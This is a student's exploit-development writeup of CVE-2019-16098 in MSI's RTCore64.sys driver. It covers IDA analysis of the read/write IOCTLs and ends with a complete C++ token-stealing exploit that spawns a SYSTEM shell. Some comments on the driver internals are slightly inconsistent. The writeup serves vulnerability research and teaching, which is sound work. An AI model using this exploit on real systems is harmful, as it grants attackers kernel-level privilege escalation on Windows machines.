# RTCore64.sys CVE-2019-16098

![](https://share.note.sx/files/4t/4t8it6pxoruz0ype9own.png)

Eecommended reading link (same as this but you do you) : [here](https://share.note.sx/8jtpz0gn#dyga2/ENKMVXw3oizDCSGw)

Poc link : [here](https://github.com/00xAuto/RTCore64.sys-CVE-2019-16098-Writeup/blob/main/poc.cpp)
Driver link : [here](https://github.com/00xAuto/RTCore64.sys-CVE-2019-16098-Writeup/blob/main/RTCore64.sys)

A driver developed by MSI and distributed with hardware monitoring and overclocking utilities like MSI Afterburner became a common use for BYOVD primitives.

In this blog, I will be covering CVE-2019-16098. Which is mainly a R/W primitive leading to an EoP. for my case.

- Please beware that this driver doesn't have alot of stuff going on, so please let me know if I missed something or if something was very unclear, I am already aware of that being possible
- Offsets here will be hardcoded. Please make sure to run `dt nt!_EPROCESS` and check for your own offsets.
- This one is pretty similar to my dell driver writeup found [here](https://github.com/00xAuto/dbutil-2-3-CVE-2021-21551-Documentation)
- I am a student. I can make mistakes, please inform me if any mistakes are found.

I would recommend taking a look at these resources here :

- [RTCore64.sys from seg-fault](https://seg-fault.gitbook.io/researchs/windows-security-research/exploit-development/rtcore64.sys-cve-2019-16098)
- [RTCore64 from idafchev](https://idafchev.github.io/research/2023/06/29/Vulnerable_Driver_Part1.html)

I also won't be reinventing the wheel, since these guys also did it before and idafchev has a more detailed writeup for understanding it. So these are recommended reads.

## 0x00. Background

The advisory says enough ([here](https://github.com/advisories/GHSA-pgj3-5w38-pg9m)) :

```
The driver in Micro-Star MSI Afterburner 4.6.2.15658 (aka RTCore64.sys and RTCore32.sys) allows any authenticated user to read and write to arbitrary memory, I/O ports, and MSRs. This can be exploited for privilege escalation, code execution under high privileges, and information disclosure. These signed drivers can also be used to bypass the Microsoft driver-signing policy to deploy malicious code.
```

![](https://share.note.sx/files/v4/v45f67k87mm4t7w3b48m.png)

it takes user input through IOCTL codes of size 0x30, then passes the struct fields directly to MmMapIoSpace as a physical address and size with no validation.

## 0x01. Driver analysis with root cause analysis

One thing I realized about this driver before we start is that it takes input as structs in a very organized way, but at the same time, if you try to write random buffer, it will not BSOD, that's because of 2 main reasons :

- The driver doesn't call the input
- The driver doesn't directly copy user input into the kernel (overwriting something for instance)

So while constructing the exploit, it won't be really a mess dealing with BSODs, rather I will start with creating the exploit directly later in this blog.

For now though, let's start by opening the driver in IDA (or whatever utility you feel the most comfortable with) and let's take a look at this driver :

![](https://share.note.sx/files/g2/g25m0wmnj76g1hkob4k5.png)

Immediately, we can see the driver symbolic name, which we will be able to use to create a HANDLE to the driver. Recall that to communicate with the driver, we need mainly 2 things after reversing the driver.

- The driver symbolic name
- I/O control codes (AKA IOCTL codes)

So far, 1 half is done.

Since the driver is small, we can easily look through each function quickly and find that one of them has alot of branches (in other words, a possible IOCTL function).

To confirm though, we need to look for the `IofCompleteRequest` method if it exists at the end of a function. If it does, you are most likely dealing with the function handling I/O requests.

For our case, you can go to the imports section in IDA found usually at the top as shown :

![](https://share.note.sx/files/1y/1y2a8odz5ba69p0zlshe.png)

Then we search (via CTRL+F) for "IofCompleteRequest" :

![](https://share.note.sx/files/3i/3irk7761ihlgqz6vc3o3.png)

Pressing on it, we see the following :

![](https://share.note.sx/files/fr/frkcb9yo7z7kvzpbdjul.png)

As shown in the image, if we double click on that function, we will see the function where it's called in.

Looking into that function more, we eventually confirm that it is indeed the IoDispatch function :

<img width="1366" height="533" alt="image" src="https://github.com/user-attachments/assets/208097b9-579d-4061-8009-54f0de03ca2c" />

Scrolling up in the decompiled code :

![](https://share.note.sx/files/kb/kbh002rd02cnzqu92pyz.png)

We see alot of switch statements and 2 IOCTL codes.

We have now found the I/O function we need.

I will be renaming it to "IoDispatch" to easily spot it in case we do anything later.

Now, since this is a public CVE, we can see that the main vulnerability resides at 2 IOCTL codes.

- 0x8000204C
- 0x80002048

One of them being the read primitive and the other being the write primitive. To easily spot them in IDA, I would recommend decompiling first then looking into each switch statement, since in the disassembly, it doesn't tell us which branch uses which IOCTL code like other drivers.

Looking into the "0x80002048" code (which is the read primitive), we see the following :

<img width="935" height="623" alt="image" src="https://github.com/user-attachments/assets/0fe2ab1c-2432-4d1b-a994-37d2a0f3d33c" />

Let's break this down :

- The first block at the top is comparing 0x30 with edx. This most likely indicates that edx stores the size of our buffer.
- The second block right below is moving a value from r10+0x8 to rcx, which indicates that when we provide an address, there needs to be values at specific offsets. In other words, we will need to create a struct. As we go further down, it will be clearer.
- Then, it moves another value from r10+0x18 to eax, and looking further down, we see more movement from r10+offset to a register.

If we were to visualize this in order, we would have something like this :

```
r10+0x8
r10+0x14
r10+0x18
r10+0x1c
```

All this while noting that the size should be 0x30 bytes (48 bytes).

So if we create a struct for our input, this is how it's supposed to look like :

```cpp
typedef struct 
{ 
    uint8_t a[8];    // 8 bytes of Nothing here
    uint64_t Address; // 8 bytes from r10+8
    uint8_t b[8];    // padding until 0x14, where 0x14 is mapped
    uint32_t size;   // from offset 0x18, we have 4 bytes till r10+1C
    uint32_t val;    // from offset 0x1C, we have 4 bytes
    uint8_t c[16];   // after 4 bytes, we are at 0x20, so from 0x20 to 0x30 is padding
} PKT; // Input Buffer
```

Let's take a look at the other IOCTL code, being "0x8000204C" :

<img width="1400" height="506" alt="image" src="https://github.com/user-attachments/assets/5822f01f-9543-4dd5-be94-8dcdc8b25f73" />

While this looks very similar to the IOCTL above, let's go through the difference by comparing them side by side :

<img width="1400" height="615" alt="image" src="https://github.com/user-attachments/assets/5df25d6c-1882-47fa-908c-045bd98ef404" />

On the right side we have the write primitive, and on the left we have the read primitive.

Let's start with the disassembly on the left.

We can first see at the highlighted block that we are moving a value (eax) into r10+0x1C, where eax came from an unknown address, being "rax+rcx", since we are moving an unknown address/value into our own struct. This basically means, whatever is in rax+rcx, gets moved to our own struct, making us able to read. Look at the following pseudo code:

```cpp
typedef struct 
{ 
    uint8_t a[8];    // 8 bytes of Nothing here
    uint64_t Address; // 8 bytes from r10+8
    uint8_t b[8];    // padding until 0x14, where 0x14 is mapped
    uint32_t size;   // from offset 0x18, we have 4 bytes till r10+1C
    uint32_t val;    // from offset 0x1C, we have 4 bytes
    uint8_t c[16];   // after 4 bytes, we are at 0x20, so from 0x20 to 0x30 is padding
} PKT; // Input Buffer

// the variable "val" is at offset 0x1C, assuming we do a read operation, if we print val, we will be able to read that specific value :
PKT p = {};
printf("[+] value dropped in our struct at offset 0x1C is : 0x%p", p.val);
```

That is basically what we are doing.

> **Note:** During live debugging, sub_113A0 was never reached for the read/write IOCTLs. The MmMapIoSpace call appears to be inlined or called indirectly through the IAT within the dispatch function itself, rather than through a dedicated helper.

As for the image on the right (our write primitive), we can see that in the highlighted block, we are writing a value to eax from r10+offset (which is our struct input), and in the next instruction, we are overwriting whatever is in "rcx+rdx" by eax, which is r10+1C for our case.

So, if we attempt to perform this operation, this is how it would look like (this is not 100% correct cpp syntax, just to make it easier to visualize):

```cpp
PKT p = {};
p.val = 0xdeadbeef; // for instance
BOOL inputBuffer = DeviceIoControl(hDevice, IOCTL_WRITE, (the struct)input,.....);
```

Where the "input" we are talking about now contains the value of 0xdeadbeef at offset 0x1C.

Now that we have covered the main issue with the driver, we can now proceed by constructing our exploit.

## 0x02. Constructing the exploit

Please note that from now on, I will be using correct cpp syntax.

This is what our struct will actually look like :

```cpp
typedef struct { uint8_t a[8]; uint64_t addr; uint8_t b[8]; uint32_t size, val; uint8_t c[16]; } PKT;
```

---

For newcomers, to construct the base exploit to confirm your findings, you need to first use [CreateFileA](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilea) and [DeviceIoControl](https://learn.microsoft.com/en-us/windows/win32/api/ioapiset/nf-ioapiset-deviceiocontrol) (assuming you have a working code and a driver name).

It will look something like this :

```cpp
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>
#include <stdio.h>

#define IOCTL_WRITE  0x8000204C  

int main() {
    HANDLE hDev = CreateFileA(
    "\\\\.\\RTCore64", 
    GENERIC_READ|GENERIC_WRITE, 
    0, 0, 
    OPEN_EXISTING,
    0, 0
    );
    
    if (hDev == INVALID_HANDLE_VALUE) 
    { 
        printf("[-] open failed: %d\n", GetLastError()); return 1; 
    }
	
    printf("[+] handle          : %p\n", hDev);
    LPVOID d[1024]; DWORD n;
    EnumDeviceDrivers(d, sizeof d, &n);
    uint64_t kbase = (uint64_t)d[0]; // ntoskrnl.exe is at 0
    printf("[+] kbase           : %llx\n", kbase);
    unsigned long long input[3];
    input[0] = 0x9941994299439941;
    DWORD cb {0};
    BOOL hResult = DeviceIoControl(
        hDev,
        IOCTL_WRITE,
        input,
        0x30,
        NULL, 0,
        &cb,
        NULL
    );
}
```

Breaking this down, we first create a handle to the driver using `CreateFileA`. This will be needed when we are trying to send data/buffer to the driver, since the first argument in the DeviceIoControl function is the device handle.

<img width="996" height="599" alt="image" src="https://github.com/user-attachments/assets/2badb52b-a6ae-476e-a404-b6bf6f409841" />

***From here : https://learn.microsoft.com/en-us/windows/win32/api/ioapiset/nf-ioapiset-deviceiocontrol***

Then, as seen above, the second parameter is the IoControlCode, along with the size right below it. For the output buffer, in our case, it will be useful when we are trying to read, since reading the address will require output from the driver itself.

---

Before we continue with creating the read and write functions, there is something worth mentioning now.

Recall the following struct :

```cpp
typedef struct 
{ 
    uint8_t a[8];    // 8 bytes of Nothing here
    uint64_t Address; // 8 bytes from r10+8
    uint8_t b[8];    // padding until 0x14, where 0x14 is mapped
    uint32_t size;   // from offset 0x18, we have 4 bytes till r10+1C
    uint32_t val;    // from offset 0x1C, we have 4 bytes
    uint8_t c[16];   // after 4 bytes, we are at 0x20, so from 0x20 to 0x30 is padding
} PKT; // Input Buffer
```

the "val" and "size" fields are 4 bytes each. This matters because pointers on x64 are 8 bytes wide, but the driver only reads or writes 4 bytes per IOCTL. This means a single call to r4/w4 can't handle a full pointer, instead we need two operations to cover all 8 bytes, which is what r8/w8 wrap up.

To further understand this, we will first need to create the R/W primitive functions, shown below :

```cpp
uint32_t r4(uint64_t a) {
    PKT p = {}; p.addr = a; p.size = 4; DWORD n;
    DeviceIoControl(hDev, IOCTL_READ, &p, sizeof p, &p, sizeof p, &n, 0);
    return p.val;
}

void w4(uint64_t a, uint32_t v) {
    PKT p = {}; p.addr = a; p.size = 4; p.val = v; DWORD n;
    DeviceIoControl(hDev, IOCTL_WRITE, &p, sizeof p, &p, sizeof p, &n, 0);
} // where 'a' is the address to be written to and 'v' is the value to be written
```

Starting with the read primitive — say we have the address `0xDEADBEEFCAFEBABE` at `r4(0x1000)` that we are trying to read. Since our function will only read the first 4 bytes, keeping in mind endianness, we will only read `0xCAFEBABE`. To read the full address, we will need to read the next 4 bytes as well, so we will read `r4(0x1000+4)`, which will return `0xDEADBEEF`. Combining them together gives us the full 8 byte address.

And this is how it will look like in cpp :

```cpp
uint64_t r8(uint64_t a) {
    uint64_t lo = r4(a);
    uint64_t hi = r4(a + 4);
    return lo | (hi << 32);
}
```

Reading is easy, what about write? How will we be able to send an 8 byte address?

Say you want to write `0xDEADBEEF'CAFEBABE` to `0x1000`.

We will first need to write the lower 4 bytes, so `0xCAFEBABE` to the lower part of 0x1000. This can be done by masking off everything above bit 31 — a bitwise AND operation with `0xFFFFFFFF`:

```
Our input address
1101 1110 1010 1101 1011 1110 1110 1111 | 1100 1010 1111 1110 1011 1010 1011 1110

The AND mask
0000 0000 0000 0000 0000 0000 0000 0000 | 1111 1111 1111 1111 1111 1111 1111 1111
```

Anything ANDed with 1 doesn't change the value of the input, anything ANDed with 0 zeros out the result. Using this technique, we will be able to write to the lower part of the target address.

Then, to write the next 4 bytes, we write with a right shift of 32 bits, targeting the upper part of the address.

```cpp
void w8(uint64_t a, uint64_t v) {
    w4(a, v & 0xFFFFFFFF); w4(a+4, v >> 32);
} // write 8 bytes
```

Now that we have our read and write primitives, let's steal the system's token!

## 0x03. Stealing the token

I already explained the process of stealing the system token previously but I will do it quickly in this one.

First, you will need to confirm your offsets using the following command :

```
dt nt!_EPROCESS
```

Which should show you something like this :

<img width="916" height="681" alt="image" src="https://github.com/user-attachments/assets/1db2e59f-a86b-4b4e-aa33-2358a8ee84be" />

Confirm your token offset by running the same command followed by "Token" :

```
dt nt!_EPROCESS Token
```

We will also need to confirm 2 more offsets, the UniqueProcessID and the ActiveProcessLink (the flink) :

<img width="413" height="116" alt="image" src="https://github.com/user-attachments/assets/504c165b-12f2-46d2-8f60-ddbbba411648" />


Since we now have everything set, we can steal the system token.

Here is the current state of our exploit so far :

```cpp
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>
#include <stdio.h>

#define IOCTL_READ   0x80002048
#define IOCTL_WRITE  0x8000204C

#define UNIQUE_PID   0x440  
#define ACTIVE_LIST  0x448  
#define TOKEN        0x4b8  

typedef struct { uint8_t a[8]; uint64_t addr; uint8_t b[8]; uint32_t size, val; uint8_t c[16]; } PKT;

HANDLE hDev;

uint32_t r4(uint64_t a) {
    PKT p = {}; p.addr = a; p.size = 4; DWORD n;
    DeviceIoControl(hDev, IOCTL_READ, &p, sizeof p, &p, sizeof p, &n, 0);
    return p.val;
}

uint64_t r8(uint64_t a) {
    uint64_t lo = r4(a);
    uint64_t hi = r4(a + 4);
    return lo | (hi << 32);
}

void w4(uint64_t a, uint32_t v) {
    PKT p = {}; p.addr = a; p.size = 4; p.val = v; DWORD n;
    DeviceIoControl(hDev, IOCTL_WRITE, &p, sizeof p, &p, sizeof p, &n, 0);
}

void w8(uint64_t a, uint64_t v) {
    w4(a, v & 0xFFFFFFFF); w4(a+4, v >> 32);
}

int main() {
    hDev = CreateFileA("\\\\.\\RTCore64", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);

    if (hDev == INVALID_HANDLE_VALUE) { printf("[-] open failed: %d\n", GetLastError()); return 1; }

    printf("[+] handle          : %p\n", hDev);
    LPVOID d[1024]; DWORD n;
    EnumDeviceDrivers(d, sizeof d, &n);
    uint64_t kbase = (uint64_t)d[0];
    printf("[+] kbase           : %llx\n", kbase);
}
```

To steal the system token, we need 2 things :

- Find the System EPROCESS address
- Find our EPROCESS address

To find the EPROCESS of the SYSTEM process, we need the difference between `PsInitialSystemProcess` and the usermode address of ntoskrnl.exe. The return value is an offset to the System's EPROCESS block — kernel base + system process offset :

```cpp
HMODULE hNt = LoadLibraryExA("ntoskrnl.exe", 0, DONT_RESOLVE_DLL_REFERENCES);

uint64_t rva = (uint64_t)GetProcAddress(hNt, "PsInitialSystemProcess") - (uint64_t)hNt;

FreeLibrary(hNt);
uint64_t sysEp = r8(kbase + rva);            
printf("[+] SYSTEM EPROCESS : %llx\n", sysEp);
uint64_t sysTok = r8(sysEp + TOKEN);
printf("[+] SYSTEM token    : %llx\n", sysTok);
```

After getting the system process, we will need to get our own EPROCESS to overwrite it with the system's token :

```cpp
uint64_t flink = r8(sysEp + ACTIVE_LIST);

while ((uint32_t)r8(flink - ACTIVE_LIST + UNIQUE_PID) != GetCurrentProcessId())
    flink = r8(flink);
    
uint64_t ourEp = flink - ACTIVE_LIST;          
printf("[+] our EPROCESS    : %llx\n", ourEp);
```

And finally, using our write function, we overwrite our token with the system's :

```cpp
w8(ourEp + TOKEN, sysTok);
printf("[+] struct size : %d\n", sizeof(PKT));
printf("[+] Token stolen. Spawning shell\n\n");  
system("cmd");
```

The final exploit :

```cpp
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>
#include <stdio.h>

#define IOCTL_READ   0x80002048
#define IOCTL_WRITE  0x8000204C

#define UNIQUE_PID   0x440  
#define ACTIVE_LIST  0x448  
#define TOKEN        0x4b8  

typedef struct { uint8_t a[8]; uint64_t addr; uint8_t b[8]; uint32_t size, val; uint8_t c[16]; } PKT;

HANDLE hDev;

uint32_t r4(uint64_t a) {
    PKT p = {}; p.addr = a; p.size = 4; DWORD n;
    DeviceIoControl(hDev, IOCTL_READ, &p, sizeof p, &p, sizeof p, &n, 0);
    return p.val;
}

uint64_t r8(uint64_t a) {
    uint64_t lo = r4(a);
    uint64_t hi = r4(a + 4);
    return lo | (hi << 32);
}

void w4(uint64_t a, uint32_t v) {
    PKT p = {}; p.addr = a; p.size = 4; p.val = v; DWORD n;
    DeviceIoControl(hDev, IOCTL_WRITE, &p, sizeof p, &p, sizeof p, &n, 0);
}

void w8(uint64_t a, uint64_t v) {
    w4(a, v & 0xFFFFFFFF); w4(a+4, v >> 32);
}

int main() {
    hDev = CreateFileA("\\\\.\\RTCore64", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);

    if (hDev == INVALID_HANDLE_VALUE) { printf("[-] open failed: %d\n", GetLastError()); return 1; }

    printf("[+] handle          : %p\n", hDev);
    LPVOID d[1024]; DWORD n;
    EnumDeviceDrivers(d, sizeof d, &n);
    uint64_t kbase = (uint64_t)d[0];
    printf("[+] kbase           : %llx\n", kbase);

    HMODULE hNt = LoadLibraryExA("ntoskrnl.exe", 0, DONT_RESOLVE_DLL_REFERENCES);
    uint64_t rva = (uint64_t)GetProcAddress(hNt, "PsInitialSystemProcess") - (uint64_t)hNt;
    FreeLibrary(hNt);

    uint64_t sysEp = r8(kbase + rva);            
    printf("[+] SYSTEM EPROCESS : %llx\n", sysEp);  
    uint64_t sysTok = r8(sysEp + TOKEN);
    printf("[+] SYSTEM token    : %llx\n", sysTok);

    uint64_t flink = r8(sysEp + ACTIVE_LIST);
    while ((uint32_t)r8(flink - ACTIVE_LIST + UNIQUE_PID) != GetCurrentProcessId())
        flink = r8(flink);
    uint64_t ourEp = flink - ACTIVE_LIST;          
    printf("[+] our EPROCESS    : %llx\n", ourEp);

    w8(ourEp + TOKEN, sysTok);
    printf("[+] struct size : %d\n", sizeof(PKT));
    printf("[+] Token stolen. Spawning shell\n\n");  
    system("cmd");
}
```

Running this exploit, we get a SYSTEM shell :

<img width="951" height="621" alt="image" src="https://github.com/user-attachments/assets/0455091a-60e7-4f22-87ed-ca151e471042" />
